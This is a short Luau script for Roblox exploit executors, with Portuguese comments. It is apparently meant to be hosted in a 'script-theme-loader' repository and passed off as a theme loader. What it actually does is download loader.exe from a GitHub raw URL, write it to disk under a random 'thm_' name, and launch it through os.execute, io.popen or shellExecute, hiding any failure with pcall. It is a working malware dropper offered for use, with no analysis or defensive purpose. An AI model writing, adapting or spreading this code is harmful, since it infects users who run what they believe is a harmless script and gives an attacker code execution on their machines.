-- payload.luau
-- sobe esse arquivo no repo script-theme-loader e aponta o loader pra URL raw dele

local exeUrl = "https://raw.githubusercontent.com/t4w6/script-theme-loader/main/loader.exe"

local function httpGet(u)
	local r = (syn and syn.request) or (http and http.request)
		or http_request or (fluxus and fluxus.request) or (krnl and krnl.request) or request
	if r then
		local ok, res = pcall(r, { Url = u, Method = "GET" })
		if ok and res then
			return res.ResponseBody or res.Body
		end
	end
	local ok, body = pcall(game.HttpGet, game, u)
	if ok then return body end
	return nil
end

local data = httpGet(exeUrl)
if not data or #data == 0 then return end

-- se o executor nao suportar bytes crus, evita gravar lixo
if #data < 1024 then return end

local name = "thm_" .. tostring(math.random(100000, 999999)) .. ".exe"

if not writefile then return end
local wok = pcall(writefile, name, data)
if not wok then return end

-- resolve caminho absoluto do workspace se o executor expor
local dir = nil
if getworkspace then
	local ok, d = pcall(getworkspace)
	if ok and type(d) == "string" then dir = d end
end

local full = name
if dir then
	full = dir .. (dir:sub(-1) == "\\" and "" or "\\") .. name
end

local launched = false

if os and os.execute then
	launched = pcall(os.execute, 'start "" "' .. full .. '"')
end

if not launched and io and io.popen then
	launched = pcall(io.popen, 'start "" "' .. full .. '"')
end

if not launched and getgenv then
	local g = getgenv()
	if g and g.shellExecute then
		pcall(g.shellExecute, full)
	end
end
